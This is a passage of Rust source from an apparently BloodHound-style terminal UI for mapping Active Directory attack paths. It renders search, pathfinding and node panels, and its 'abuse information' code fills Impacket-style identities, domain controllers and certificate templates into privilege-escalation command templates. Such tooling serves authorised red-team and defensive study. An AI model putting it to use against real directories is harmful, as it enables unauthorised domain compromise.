        .ok()
        .and_then(|value| value.parse::<usize>().ok())
        .filter(|value| *value > 0)
}

#[cfg(unix)]
fn terminal_ioctl_size() -> Option<(usize, usize)> {
    fn ioctl_size(fd: libc::c_int) -> Option<(usize, usize)> {
        let mut size = libc::winsize {
            ws_row: 0,
            ws_col: 0,
            ws_xpixel: 0,
            ws_ypixel: 0,
        };
        let rc = unsafe { libc::ioctl(fd, libc::TIOCGWINSZ, &mut size) };
        (rc == 0 && size.ws_col > 0 && size.ws_row > 0)
            .then_some((size.ws_col as usize, size.ws_row as usize))
    }
    ioctl_size(libc::STDOUT_FILENO).or_else(|| ioctl_size(libc::STDIN_FILENO))
}

#[cfg(not(unix))]
fn terminal_ioctl_size() -> Option<(usize, usize)> {
    None
}

fn terminal_command_number(program: &str, args: &[&str]) -> Option<usize> {
    let output = Command::new(program).args(args).output().ok()?;
    if !output.status.success() {
        return None;
    }
    String::from_utf8_lossy(&output.stdout)
        .trim()
        .parse::<usize>()
        .ok()
        .filter(|value| *value > 0)
}

fn ui_header_line(graph: &Graph, width: usize) -> String {
    let base = format!(
        "ArtBlood UI | nodes={} edges={} | 'h' help | 'q' exits",
        graph.nodes.len(),
        graph.edges.len()
    );
    let suffix = format!(" | {UI_HELP_BUTTON}");
    let suffix_width = ui_display_width(&suffix);
    if width <= ui_display_width(UI_HELP_BUTTON) {
        return ui_clip(UI_HELP_BUTTON, width);
    }
    if width <= suffix_width {
        return ui_clip(&suffix, width);
    }
    format!("{}{}", ui_pad(&base, width - suffix_width), suffix)
}

fn add_header_hitboxes(state: &mut UiState, line: &str, width: usize) {
    state
        .hitboxes
        .push(ui_hitbox(1, width, 1, 1, UiClickAction::DisplayOnly, line));
    let help_width = ui_display_width(UI_HELP_BUTTON);
    if width >= help_width && ui_display_width(line) >= help_width {
        state.hitboxes.push(ui_hitbox(
            width - help_width + 1,
            width,
            1,
            1,
            UiClickAction::OpenHelp,
            UI_HELP_BUTTON,
        ));
    }
}

fn add_top_hitboxes(state: &mut UiState, line: &str, width: usize) {
    state
        .hitboxes
        .push(ui_hitbox(1, width, 2, 2, UiClickAction::DisplayOnly, line));
    let (input_label, focus) = if line.starts_with("Custom query name: ") {
        ("Custom query name: ", UiFocus::CustomQueryName)
    } else {
        ("Query: ", UiFocus::Query)
    };
    if let Some(query_start) = line.find(input_label) {
        let x1 = ui_char_count(&line[..query_start]) + ui_char_count(input_label) + 1;
        let x2 = line
            .find("[X]")
            .map(|pos| ui_char_count(&line[..pos]).saturating_sub(1))
            .unwrap_or(width);
        state.hitboxes.push(ui_hitbox(
            x1,
            x2.max(x1),
            2,
            2,
            UiClickAction::Focus(focus),
            line,
        ));
    }
    if let Some(pos) = line.find("[X]") {
        let x1 = ui_char_count(&line[..pos]) + 1;
        state.hitboxes.push(ui_hitbox(
            x1,
            x1 + 2,
            2,
            2,
            UiClickAction::ClearInput(focus),
            line,
        ));
    }
    let actions = if state.pending_custom_query.is_some() {
        vec![
            ("[SAVE]", UiClickAction::SaveCustomQuery),
            ("[CANCEL]", UiClickAction::CancelCustomQuerySave),
        ]
    } else {
        vec![
            ("[▶RUN QUERY]", UiClickAction::RunQuery),
            ("[ADD TO CUSTOM QUERIES]", UiClickAction::AddCustomQuery),
        ]
    };
    for (label, action) in actions {
        if let Some(pos) = line.find(label) {
            let x1 = ui_char_count(&line[..pos]) + 1;
            let x2 = x1 + ui_char_count(label).saturating_sub(1);
            state.hitboxes.push(ui_hitbox(x1, x2, 2, 2, action, label));
        }
    }
}

fn ui_focus_value(state: &UiState, focus: UiFocus, value: &str) -> String {
    if state.focus == Some(focus) {
        let cursor = ui_input_cursor(state, focus).min(ui_char_count(value));
        let byte_idx = ui_byte_index(value, cursor);
        format!("[{}|{}]", &value[..byte_idx], &value[byte_idx..])
    } else if value.is_empty() {
        "<empty>".to_owned()
    } else {
        value.to_owned()
    }
}

fn ui_query_line(state: &UiState, width: usize) -> String {
    let (prefix, suffix, focus, value) = if state.pending_custom_query.is_some() {
        (
            "Custom query name: ",
            " [X]    [SAVE] [CANCEL]",
            UiFocus::CustomQueryName,
            state.custom_query_name.as_str(),
        )
    } else {
        (
            "Query: ",
            " [X]    [▶RUN QUERY] [ADD TO CUSTOM QUERIES]",
            UiFocus::Query,
            state.query.as_str(),
        )
    };
    let available = width
        .saturating_sub(ui_char_count(prefix) + ui_char_count(suffix))
        .max(1);
    format!(
        "{prefix}{}{suffix}",
        ui_clip_tail(&ui_focus_value(state, focus, value), available)
    )
}

fn ui_input_line(state: &UiState, focus: UiFocus, label: &str, width: usize) -> String {
    const SUFFIX: &str = " [X]";
    let prefix = format!("{label}: ");
    let available = width
        .saturating_sub(ui_char_count(&prefix) + ui_char_count(SUFFIX))
        .max(1);
    format!(
        "{prefix}{}{SUFFIX}",
        ui_clip_tail(&ui_input_render_value(state, focus), available)
    )
}

fn ui_input_render_value(state: &UiState, focus: UiFocus) -> String {
    ui_focus_value(state, focus, ui_input_value(state, focus))
}

fn ui_clip_tail(value: &str, width: usize) -> String {
    let len = ui_char_count(value);
    if len <= width {
        return value.to_owned();
    }
    if width <= 3 {
        return ".".repeat(width);
    }
    let keep = width - 3;
    let start = ui_byte_index(value, len.saturating_sub(keep));
    format!("...{}", &value[start..])
}

fn ui_left_clear_position(line: &str) -> Option<(UiFocus, usize)> {
    let focus = if line.starts_with("term: ") {
        UiFocus::Search
    } else if line.starts_with("from: ") {
        UiFocus::PathFrom
    } else if line.starts_with("to: ") {
        UiFocus::PathTo
    } else {
        return None;
    };
    line.find("[X]").map(|pos| (focus, pos))
}

fn ui_node_input_click_action(state: &UiState, focus: UiFocus) -> UiClickAction {
    if ui_input_value(state, focus).trim().is_empty() {
        UiClickAction::Focus(focus)
    } else {
        UiClickAction::OpenInputFieldNode(focus)
    }
}

fn ui_open_input_field_node(graph: &Graph, state: &mut UiState, focus: UiFocus) -> Result<()> {
    let value = ui_input_value(state, focus).trim().to_owned();
    if value.is_empty() {
        state.focus = Some(focus);
        ui_clamp_input_cursor(state, focus);
        state.message = format!("focused {}", focus.label());
        return Ok(());
    }
    if let Some(id) = graph.resolve_nodes(&value).into_iter().next() {
        ui_open_node(graph, state, id)?;
        state.focus = Some(focus);
    } else {
        state.focus = Some(focus);
        ui_clamp_input_cursor(state, focus);
        state.message = format!("no node resolved from {} field", focus.label());
    }
    Ok(())
}

fn ui_column_at(state: &UiState, x: usize, _y: usize) -> UiColumn {
    if let Some(column) = state.expanded_column {
        return column;
    }
    let (left_width, center_width, _) = ui_layout_widths(state.terminal_width);
    let center_x1 = left_width + 4;
    let center_x2 = center_x1 + center_width.saturating_sub(1);
    if x <= left_width {
        UiColumn::Left
    } else if x >= center_x1 && x <= center_x2 {
        UiColumn::Center
    } else {
        UiColumn::Right
    }
}

fn ui_active_layout_widths(state: &UiState) -> (usize, usize, usize) {
    match state.expanded_column {
        Some(UiColumn::Left) => (state.terminal_width, 0, 0),
        Some(UiColumn::Center) => (0, state.terminal_width, 0),
        Some(UiColumn::Right) => (0, 0, state.terminal_width),
        None => ui_layout_widths(state.terminal_width),
    }
}

fn ui_layout_widths(width: usize) -> (usize, usize, usize) {
    let separators = 6;
    let available = width.saturating_sub(separators);
    let mut side = available / 5;
    if available >= 100 {
        side = side.max(24);
    } else {
        side = side.max(18);
    }
    let min_center = if available >= 100 { 48 } else { 30 };
    if side * 2 + min_center > available {
        side = available.saturating_sub(min_center) / 2;
    }
    let center = available.saturating_sub(side * 2);
    (side, center, side)
}

const UI_HELP_BUTTON: &str = "[Help]";
const UI_COLUMN_TOGGLE_BUTTON: &str = "🔁";

fn ui_column_display_line(content: &str, row: usize, width: usize) -> String {
    if row != 0 {
        return content.to_owned();
    }
    let toggle_width = ui_display_width(UI_COLUMN_TOGGLE_BUTTON);
    if width <= toggle_width {
        return ui_clip(UI_COLUMN_TOGGLE_BUTTON, width);
    }
    format!(
        "{}{}",
        ui_pad(content, width - toggle_width),
        UI_COLUMN_TOGGLE_BUTTON
    )
}

fn ui_column_header_style_spans(
    content: &str,
    column_x1: usize,
    column_width: usize,
    title_color: u8,
) -> Vec<UiStyleSpan> {
    if column_width == 0 {
        return Vec::new();
    }
    let toggle_width = ui_display_width(UI_COLUMN_TOGGLE_BUTTON).min(column_width);
    let title_width = ui_display_width(content).min(column_width.saturating_sub(toggle_width));
    let mut spans = Vec::with_capacity(2);
    if title_width > 0 {
        spans.push(UiStyleSpan {
            x1: column_x1,
            x2: column_x1 + title_width - 1,
            color: title_color,
            button: false,
        });
    }
    spans.push(UiStyleSpan {
        x1: column_x1 + column_width - toggle_width,
        x2: column_x1 + column_width - 1,
        color: UI_COLOR_DEFAULT,
        button: true,
    });
    spans
}

fn ui_left_panel(graph: &Graph, state: &UiState, width: usize) -> Vec<UiPanelLine> {
    let mut lines = vec![
        UiPanelLine::text("SEARCH"),
        UiPanelLine::clickable(
            ui_input_line(state, UiFocus::Search, "term", width),
            ui_node_input_click_action(state, UiFocus::Search),
        ),
        UiPanelLine::text(String::new()),
        UiPanelLine::text("PATHFINDING"),
        UiPanelLine::clickable(
            ui_input_line(state, UiFocus::PathFrom, "from", width),
            ui_node_input_click_action(state, UiFocus::PathFrom),
        ),
        UiPanelLine::clickable(
            ui_input_line(state, UiFocus::PathTo, "to", width),
            ui_node_input_click_action(state, UiFocus::PathTo),
        ),
        UiPanelLine::clickable("[▶RUN PATH FIND]", UiClickAction::RunPath),
        UiPanelLine::text(String::new()),
        UiPanelLine::text("autocomplete:"),
    ];
    if state.suggestions.is_empty() {
        lines.push(UiPanelLine::clickable(
            "  click search/from/to field",
            UiClickAction::Focus(UiFocus::Search),
        ));
    } else {
        for (idx, id) in state.suggestions.iter().take(8).enumerate() {
            let kind = graph
                .node(*id)
                .map(|node| node.kind.to_string())
                .unwrap_or_else(|| "Unknown".to_owned());
            lines.push(UiPanelLine::clickable(
                format!("  {}. {} [{}]", idx + 1, graph.node_name(*id), kind),
                UiClickAction::OpenSuggestion(idx),
            ));
        }
    }
    lines.push(UiPanelLine::text(String::new()));
    lines.push(UiPanelLine::clickable(
        "[🩸BLOOD🩸]",
        UiClickAction::RunBlood,
    ));
    lines.push(UiPanelLine::text(String::new()));
    lines.push(UiPanelLine::text("PRE-BUILT SEARCHES"));
    lines.push(UiPanelLine::text(String::new()));
    lines.push(UiPanelLine::text("CUSTOM QUERIES"));
    if state.custom_queries.is_empty() {
        lines.push(UiPanelLine::text("  No custom queries saved"));
    } else {
        for (index, entry) in state.custom_queries.iter().enumerate() {
            let prefix = format!("  {} ", entry.name);
            let text = format!("{prefix}[X]");
            let x1 = ui_char_count(&prefix) + 1;
            lines.push(UiPanelLine::clickable_with_spans(
                text,
                UiClickAction::RunCustomQuery(index),
                vec![UiTextSpan {
                    x1,
                    x2: x1 + ui_char_count("[X]").saturating_sub(1),
                    label: format!("delete custom query {}", entry.name),
                    action: UiClickAction::RequestDeleteCustomQuery(index),
                    color: None,
                }],
            ));
        }
    }
    let searches = ui_prebuilt_searches();
    for section in UiPrebuiltSection::ALL {
        lines.push(UiPanelLine::text(String::new()));
        lines.push(UiPanelLine::text(section.title()));
        for (idx, search) in searches
            .iter()
            .enumerate()
            .filter(|(_, search)| search.action.section() == section)
        {
            lines.push(UiPanelLine::clickable(
                format!("  {}", search.title),
                UiClickAction::RunPrebuilt(idx),
            ));
        }
    }
    lines
}

fn ui_center_panel(state: &UiState, body_height: usize) -> Vec<String> {
    let mut lines = vec![state.center_title.clone()];
    let content_height = body_height.saturating_sub(1);
    let start = state.center_offset.min(state.center_lines.len());
    let end = start
        .saturating_add(content_height)
        .min(state.center_lines.len());
    lines.extend(state.center_lines[start..end].iter().cloned());
    lines
}

fn ui_right_panel(graph: &Graph, state: &UiState) -> Vec<String> {
    ui_right_panel_rows(graph, state)
        .into_iter()
        .map(|line| line.text)
        .collect()
}

fn ui_right_panel_rows(graph: &Graph, state: &UiState) -> Vec<UiPanelLine> {
    if ui_state_shows_check_also(state) {
        return ui_help_check_also_rows();
    }
    if let Some(edge_id) = state.selected_edge {
        return ui_right_edge_panel(graph, state, edge_id)
            .into_iter()
            .map(UiPanelLine::text)
            .collect();
    }

    let mut lines = vec![UiPanelLine::text("OBJECT INFORMATION")];
    let Some(id) = state.selected else {
        lines.push(UiPanelLine::text("No object selected"));
        lines.push(UiPanelLine::text("Use search <text> and open <n>."));
        return lines;
    };
    lines.push(UiPanelLine::text(graph.node_name(id)));
    lines.push(UiPanelLine::text(String::new()));
    match ui_right_node_detail_rows(graph, id) {
        Ok(detail) => lines.extend(detail),
        Err(error) => lines.push(UiPanelLine::text(error.to_string())),
    }
    let outgoing = graph.outgoing_edges(id).count();
    let incoming = graph.incoming_edges(id).count();
    lines.push(UiPanelLine::text(String::new()));
    lines.push(UiPanelLine::text(format!("Outgoing edges: {outgoing}")));
    lines.push(UiPanelLine::text(format!("Incoming edges: {incoming}")));
    lines.push(UiPanelLine::text("[🔗SHOW EDGES]"));
    if let Some(node) = graph.node(id) {
        match node.kind {
            NodeKind::User => {
                lines.push(UiPanelLine::text("[👥MEMBER OF]"));
                lines.push(UiPanelLine::text("[💻SESSIONS]"));
            }
            NodeKind::Group => {
                lines.push(UiPanelLine::text("[👥MEMBERS]"));
            }
            _ => {}
        }
    }
    if ui_node_is_owned(graph, state, id) {
        lines.push(UiPanelLine::text("[💀OWNED💀] marked"));
    } else {
        lines.push(UiPanelLine::text("[💀OWNED💀]"));
    }
    lines
}

fn ui_state_shows_help(state: &UiState) -> bool {
    state.center_title == "Help"
        || (state.center_title == "Welcome"
            && state
                .center_lines
                .first()
                .is_some_and(|line| line == VERSION_DISPLAY))
}

fn ui_state_shows_check_also(state: &UiState) -> bool {
    state.center_title == "Help"
        || (ui_state_shows_help(state) && state.selected.is_none() && state.selected_edge.is_none())
}

fn ui_help_check_also_rows() -> Vec<UiPanelLine> {
    [
        "Check also:",
        "",
        "ArtScan",
        "Multiplatform, fast, smart and tiny",
        "port scanner written in C",
        "https://github.com/art3x/ascan",
        "",
        "ArtWeb",
        "Lightweight Cross-Platform HTTP(S)",
        "Server written in C",
        "https://github.com/art3x/artweb",
    ]
    .into_iter()
    .map(UiPanelLine::text)
    .collect()
}

#[cfg(test)]
fn ui_query_filter_for_right_line(
    graph: &Graph,
    state: &UiState,
    line: &str,
) -> Option<UiQueryFilter> {
    let id = state.selected?;
    let node = graph.node(id)?;
    let (label, _) = line.split_once(':')?;
    let make = |key: &str, value: QueryLiteral| UiQueryFilter {
        kind: node.kind,
        key: key.to_owned(),
        value,
    };

    match label.trim() {
        "Internal ID" => return Some(make("id", QueryLiteral::Number(id.to_string()))),
        "Node Type" => {
            return Some(make(
                "kind",
                QueryLiteral::String(node.kind.as_str().to_owned()),
            ))
        }
        "Name" => {
            return Some(make(
                "name",
                QueryLiteral::String(graph.str(node.primary_name).to_owned()),
            ))
        }
        "Object ID" => {
            return node.object_id.map(|value| {
                make(
                    "objectid",
                    QueryLiteral::String(graph.str(value).to_owned()),
                )
            })
        }
        "SID" => {
            return node
                .sid
                .map(|value| make("sid", QueryLiteral::String(graph.str(value).to_owned())))
        }
        "Distinguished Name" => {
            return node.distinguished_name.map(|value| {
                make(
                    "distinguishedname",
                    QueryLiteral::String(graph.str(value).to_owned()),
                )
            })
        }
        "Tier Zero" => {
            return Some(make(
                "tierzero",
                QueryLiteral::Bool(ui_node_has_effective_bitmap(graph, id, "tier_zero")),
            ))
        }
        "High Value" => {
            return Some(make(
                "highvalue",
                QueryLiteral::Bool(
                    ui_node_has_effective_bitmap(graph, id, "high_value")
                        || ui_node_has_effective_bitmap(graph, id, "tier_zero"),
                ),
            ))
        }
        "Owned" => {
            return Some(make(
                "owned",
                QueryLiteral::Bool(node.flags.contains(NodeFlags::OWNED)),
            ))
        }
        _ => {}
    }

    let mut sections = ui_detail_sections_for_kind(node.kind);
    sections.push(UiDetailSection {
        title: "Collection",
        fields: vec![
            UiDetailField::new("Source File", &["source_file", "source"]),
            UiDetailField::new("Schema Version", &["schema_version"]),
            UiDetailField::new(
                "Last Collected",
                &["lastcollected", "lastcollectedbybloodhound"],
            ),
            UiDetailField::new(
                "Last Seen by BloodHound",
                &["lastseen", "lastseenbybloodhound"],
            ),
        ],
    });
    if let Some(field) = sections
        .iter()
        .flat_map(|section| section.fields.iter())
        .find(|field| field.label == label.trim())
    {
        if let Some(value) = ui_flag_detail_value(graph, id, node, field.aliases)
            .and_then(|value| value.parse::<bool>().ok())
        {
            return Some(make(field.aliases[0], QueryLiteral::Bool(value)));
        }
        if let Some((key, value)) = ui_find_node_prop(graph, id, field.aliases) {
            if !ui_searchable_query_key(key) {
                return None;
            }
            return Some(make(
                &key.to_ascii_lowercase(),
                ui_query_literal(graph, value),
            ));
        }
    }

    graph
        .node_props
        .get(id as usize)?
        .iter()
        .find_map(|(key, value)| {
            let key = graph.str(*key);
            (ui_titleize_property_key(key) == label.trim() && ui_searchable_query_key(key))
                .then(|| make(&key.to_ascii_lowercase(), ui_query_literal(graph, value)))
        })
}

fn ui_searchable_query_key(key: &str) -> bool {
    !key.is_empty()
        && key
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '_' | '-' | '.'))
}

fn ui_query_literal(graph: &Graph, value: &PropertyValue) -> QueryLiteral {
    match value {
        PropertyValue::String(value) => QueryLiteral::String(graph.str(*value).to_owned()),
        PropertyValue::Bool(value) => QueryLiteral::Bool(*value),
        PropertyValue::I64(value) => QueryLiteral::Number(value.to_string()),
        PropertyValue::U64(value) => QueryLiteral::Number(value.to_string()),
        PropertyValue::F64(value) => QueryLiteral::Number(value.to_string()),
    }
}

fn ui_right_edge_panel(graph: &Graph, state: &UiState, edge_id: EdgeId) -> Vec<String> {
    let Some(edge) = graph.edge(edge_id) else {
        return vec![
            "ABUSE INFORMATION".to_owned(),
            format!("Edge {edge_id} no longer exists"),
        ];
    };
    let source_kind = graph
        .node(edge.src)
        .map(|node| node.kind)
        .unwrap_or(NodeKind::Unknown);
    let target_kind = graph
        .node(edge.dst)
        .map(|node| node.kind)
        .unwrap_or(NodeKind::Unknown);
    let (_, _, width) = ui_active_layout_widths(state);
    let relationship = ui_edge_display_kind(graph, edge_id);
    let mut lines = vec!["ABUSE INFORMATION".to_owned()];
    lines.extend(
        UiRelationshipHelpTab::ALL
            .into_iter()
            .map(UiRelationshipHelpTab::button),
    );
    lines.extend([
        String::new(),
        format!("Relation: {relationship}"),
        format!("Source: [{source_kind}] {}", graph.node_name(edge.src)),
        format!("Target: [{target_kind}] {}", graph.node_name(edge.dst)),
        String::new(),
        state.relationship_help_tab.label().to_owned(),
        String::new(),
    ]);

    if relationship.eq_ignore_ascii_case("WriteDacl") {
        lines.extend(match state.relationship_help_tab {
            UiRelationshipHelpTab::General => ui_write_dacl_general_lines(graph, edge, width),
            UiRelationshipHelpTab::LinuxAbuse => {
                ui_write_dacl_linux_abuse_lines(graph, edge, width)
            }
            UiRelationshipHelpTab::WindowsAbuse => {
                ui_write_dacl_windows_abuse_lines(graph, edge, width)
            }
            UiRelationshipHelpTab::Opsec => ui_write_dacl_opsec_lines(width),
            UiRelationshipHelpTab::References => ui_write_dacl_reference_lines(width),
        });
    } else if ui_relationship_has_help(&relationship) {
        lines.extend(ui_generated_relationship_help_lines(
            graph,
            edge,
            &relationship,
            state.relationship_help_tab,
            width,
        ));
    } else {
        ui_push_right_paragraph(
            &mut lines,
            "No abuse information available for this relationship.",
            width,
        );
    }
    ui_expand_abuse_code_lines(graph, edge, &relationship, &mut lines);
    lines
}

#[derive(Debug)]
struct UiAbuseCommandContext {
    relationship: Option<String>,
    source_kind: NodeKind,
    target_kind: NodeKind,
    source_identity: String,
    target_identity: String,
    source_account: Option<String>,
    target_account: Option<String>,
    source_domain: Option<String>,
    target_domain: Option<String>,
    domain_netbios: Option<String>,
    source_dn: Option<String>,
    target_dn: Option<String>,
    domain_dn: Option<String>,
    source_sid: Option<String>,
    target_sid: Option<String>,
    target_id: Option<String>,
    source_host: Option<String>,
    source_ip: Option<String>,
    target_host: Option<String>,
    target_ip: Option<String>,
    dc_host: Option<String>,
    source_dc_host: Option<String>,
    source_dc_ip: Option<String>,
    dc_ip: Option<String>,
    ca_name: Option<String>,
    ca_host: Option<String>,
    template_name: Option<String>,
    template_dn: Option<String>,
}

impl UiAbuseCommandContext {
    #[cfg(test)]
    fn from_edge(graph: &Graph, edge: &abh_schema::EdgeRecord) -> Self {
        Self::from_edge_with_relationship(graph, edge, None)
    }

    fn from_edge_with_relationship(
        graph: &Graph,
        edge: &abh_schema::EdgeRecord,
        relationship: Option<&str>,
    ) -> Self {
        let source = graph.node(edge.src);
        let target = graph.node(edge.dst);
        let source_kind = source.map(|node| node.kind).unwrap_or(NodeKind::Unknown);
        let target_kind = target.map(|node| node.kind).unwrap_or(NodeKind::Unknown);
        let source_domain = ui_abuse_node_domain(graph, edge.src);
        let target_domain = ui_abuse_node_domain(graph, edge.dst);
        let infrastructure_domain = target_domain.as_deref().or(source_domain.as_deref());
        let dc = ui_unique_abuse_node(graph, NodeKind::Computer, infrastructure_domain, |node| {
            graph.is_effective_domain_controller(node.id)
        });
        let source_dc = ui_unique_abuse_node(
            graph,
            NodeKind::Computer,
            source_domain.as_deref(),
            |node| graph.is_effective_domain_controller(node.id),
        );
        let ca = ui_abuse_related_node(graph, edge, NodeKind::EnterpriseCA, infrastructure_domain);
        let template =
            ui_abuse_related_node(graph, edge, NodeKind::CertTemplate, infrastructure_domain);
        let domain_node =
            ui_unique_abuse_node(graph, NodeKind::Domain, infrastructure_domain, |_| true);
        let source_account = ui_abuse_account_name(graph, edge.src, true);
        let target_account = ui_abuse_account_name(graph, edge.dst, false);
        let domain_netbios = [Some(edge.src), Some(edge.dst), domain_node]
            .into_iter()
            .flatten()
            .find_map(|id| {
                blood_string_prop(graph, id, &["netbios", "netbiosname", "domainnetbiosname"])
            })
            .or_else(|| {
                source_domain
                    .as_deref()
                    .or(target_domain.as_deref())
                    .and_then(|domain| domain.split('.').next())
                    .filter(|value| !value.is_empty())
                    .map(str::to_owned)
            });

        Self {
            relationship: relationship.map(str::to_owned),
            source_kind,
            target_kind,
            source_identity: graph.node_name(edge.src).to_owned(),
            target_identity: graph.node_name(edge.dst).to_owned(),
            source_account,
            target_account,
            source_domain,
            target_domain,
            domain_netbios,
            source_dn: ui_abuse_node_dn(graph, edge.src),
            target_dn: ui_abuse_node_dn(graph, edge.dst),
            domain_dn: domain_node.and_then(|id| ui_abuse_node_dn(graph, id)),
            source_sid: ui_abuse_node_sid(graph, edge.src),
            target_sid: ui_abuse_node_sid(graph, edge.dst),
            target_id: target
                .and_then(|node| node.object_id)
                .map(|value| graph.str(value).to_owned()),
            source_host: ui_abuse_node_host(graph, edge.src),
            source_ip: ui_abuse_node_ip(graph, edge.src),
            target_host: ui_abuse_node_host(graph, edge.dst),
            target_ip: ui_abuse_node_ip(graph, edge.dst),
            dc_host: dc.and_then(|id| ui_abuse_node_host(graph, id)),
            source_dc_host: source_dc.and_then(|id| ui_abuse_node_host(graph, id)),
            source_dc_ip: source_dc.and_then(|id| ui_abuse_node_ip(graph, id)),
            dc_ip: dc.and_then(|id| ui_abuse_node_ip(graph, id)),
            ca_name: ca.map(|id| ui_abuse_short_name(graph, id)),
            ca_host: ca
                .and_then(|id| {
                    blood_string_prop(
                        graph,
                        id,
                        &[
                            "computername",
                            "hostname",
                            "dnshostname",
                            "dnsname",
                            "caserver",
                        ],
                    )
                })
                .or_else(|| dc.and_then(|id| ui_abuse_node_host(graph, id))),
            template_name: template.map(|id| ui_abuse_short_name(graph, id)),
            template_dn: template.and_then(|id| ui_abuse_node_dn(graph, id)),
        }
    }

    fn authentication_domain(&self) -> &str {
        self.source_domain
            .as_deref()
            .or(self.target_domain.as_deref())
            .unwrap_or("<DOMAIN>")
    }

    fn controlled_account(&self) -> &str {
        if matches!(self.source_kind, NodeKind::User | NodeKind::Computer) {
            self.source_account
                .as_deref()
                .unwrap_or("<CONTROLLED_USER>")
        } else {
            "<CONTROLLED_USER>"
        }
    }

    fn target_user(&self) -> &str {
        if matches!(self.target_kind, NodeKind::User | NodeKind::Computer) {
            self.target_account.as_deref().unwrap_or("<TARGET_USER>")
        } else {
            "<TARGET_USER>"
        }
    }

    fn membership_user(&self) -> &str {
        if matches!(self.source_kind, NodeKind::User | NodeKind::Computer) {
            self.source_account.as_deref().unwrap_or("<USER>")
        } else {
            "<USER>"
        }
    }

    fn owner_principal(&self) -> &str {
        if matches!(self.source_kind, NodeKind::User | NodeKind::Computer) {
            self.source_account
                .as_deref()
                .unwrap_or("<OWNER_PRINCIPAL>")
        } else {
            "<OWNER_PRINCIPAL>"
        }
    }
}

fn ui_expand_abuse_code_lines(
    graph: &Graph,
    edge: &abh_schema::EdgeRecord,
    relationship: &str,
    lines: &mut [String],
) {
    let context =
        UiAbuseCommandContext::from_edge_with_relationship(graph, edge, Some(relationship));
    for line in lines.iter_mut().filter(|line| line.starts_with("  ")) {
        *line = ui_expand_abuse_command(line, &context);
    }
}

fn ui_expand_abuse_command(command: &str, context: &UiAbuseCommandContext) -> String {
    let auth_domain = context.authentication_domain();
    let controlled = context.controlled_account();
    let source_account = context.source_account.as_deref().unwrap_or(controlled);
    let source_upn = if matches!(context.source_kind, NodeKind::User | NodeKind::Computer) {
        format!("{source_account}@{auth_domain}")
    } else if context.source_identity.contains('@') {
        context.source_identity.clone()
    } else {
        format!("{controlled}@{auth_domain}")
    };
    let target_account = context
        .target_account
        .as_deref()
        .unwrap_or("<TARGET_OBJECT>");
    let destination_domain = context.target_domain.as_deref().unwrap_or(auth_domain);
    let target_upn = if matches!(context.target_kind, NodeKind::User | NodeKind::Computer) {
        format!("{target_account}@{}", destination_domain)
    } else if context.target_identity.contains('@') {
        context.target_identity.clone()
    } else {
        format!("{}@{}", context.target_user(), destination_domain)
    };
    let is_allowed_to_delegate = context
        .relationship
        .as_deref()
        .is_some_and(|value| value.eq_ignore_ascii_case("AllowedToDelegate"))
        || command.contains("/user:victim")
        || command.contains("'domain/victim'");
    let is_external_victim = context.relationship.as_deref().is_some_and(|value| {
        matches!(
            value.to_ascii_lowercase().as_str(),
            "adcsesc9a" | "adcsesc9b" | "adcsesc10a" | "adcsesc10b"
        )
    });
    let victim_account = if is_allowed_to_delegate {
        controlled
    } else if is_external_victim {
        "<VICTIM>"
    } else {
        target_account
    };
    let victim_upn = if is_allowed_to_delegate {
        source_upn.clone()
    } else if is_external_victim {
        format!("<VICTIM>@{auth_domain}")
    } else {
        target_upn.clone()
    };
    let victim_computer_account = if is_external_victim {
        "<VICTIM>$".to_owned()
    } else {
        target_account.to_owned()
    };
    let target_group = if context.target_kind == NodeKind::Group {
        context
            .target_account
            .as_deref()
            .unwrap_or("<TARGET_GROUP>")
    } else {
        "<TARGET_GROUP>"
    };
    let target_object = target_account;
    let target_user = context.target_user();
    let membership_user = context.membership_user();
    let owner_principal = context.owner_principal();
    let target_computer = context
        .target_host
        .as_deref()
        .unwrap_or("<TARGET_COMPUTER>");
    let victim_host = if is_external_victim {
        "<VICTIM_HOST>"
    } else {
        target_computer
    };
    let target_host = if is_external_victim {
        "<TARGET_COMPUTER_FQDN>"
    } else {
        target_computer
    };
    let target_dn = context.target_dn.as_deref().unwrap_or("<TARGET_DN>");
    let source_dn = context
        .source_dn
        .as_deref()
        .unwrap_or("<CONTROLLED_USER_DN>");
    let victim_dn = if is_external_victim {
        "<VICTIM_DN>"
    } else {
        target_dn
    };
    let domain_dn = context
        .domain_dn
        .as_deref()
        .or(context.target_dn.as_deref())
        .unwrap_or("<DOMAIN_DN>");
    let template_dn = context.template_dn.as_deref().unwrap_or(target_dn);
    let dc_host = context.dc_host.as_deref().unwrap_or("<DOMAIN_CONTROLLER>");
    let source_dc_host = context
        .source_dc_host
        .as_deref()
        .unwrap_or("<SOURCE_DOMAIN_CONTROLLER>");
    let dc_ip = context.dc_ip.as_deref().unwrap_or("<DC_IP>");
    let ca_name = context.ca_name.as_deref().unwrap_or("<CA_NAME>");
    let ca_host = context.ca_host.as_deref().unwrap_or("<CA_SERVER>");
    let template_name = context.template_name.as_deref().unwrap_or("<TEMPLATE>");
    let impersonated_sid = "<IMPERSONATED_USER_SID>";
    let target_netbios = context
        .target_domain
        .as_deref()
        .and_then(|value| value.split('.').next())
        .filter(|value| !value.is_empty())
        .unwrap_or("<TARGET_NETBIOS>");
    let target_dc_identity = format!("{target_netbios}\\{dc_host}");
    let domain_netbios = context
        .domain_netbios
        .as_deref()
        .unwrap_or("<DOMAIN_NETBIOS>");
    let impacket_identity = format!("'{auth_domain}'/'{controlled}':'<PASSWORD>'");
    let slash_identity = format!("{auth_domain}/{controlled}:<PASSWORD>");
    let delegation_identity = format!("'{auth_domain}/{controlled}'");
    let attacker_machine_identity = format!("{auth_domain}/<ATTACKER_MACHINE>$:<PASSWORD>");
    let impersonated_upn = format!("<IMPERSONATED_USER>@{destination_domain}");
    let impersonated_identity = format!("{destination_domain}\\<IMPERSONATED_USER>");
    let domain_admin_identity = format!("{destination_domain}\\Administrator");
    let template_identity = format!("{template_name}@{destination_domain}");
    let target_pfx = if is_external_victim {
        "<IMPERSONATED_USER>.pfx"
    } else {
        "<TARGET>.pfx"
    };

    // A few upstream examples use a display-name placeholder where the command
    // needs the source account or the target computer's host name.
    let mut command = command.to_owned();
    if context.source_identity != controlled {
        command = command.replace(
            &format!("/user:{}$", context.source_identity),
            &format!("/user:{controlled}"),
        );
    }
    command = command
        .replace(
            &format!("-principal '{}'", context.source_identity),
            &format!("-principal '{source_account}'"),
        )
        .replace(
            &format!("-principal \"{}\"", context.source_identity),
            &format!("-principal \"{source_account}\""),
        )
        .replace(
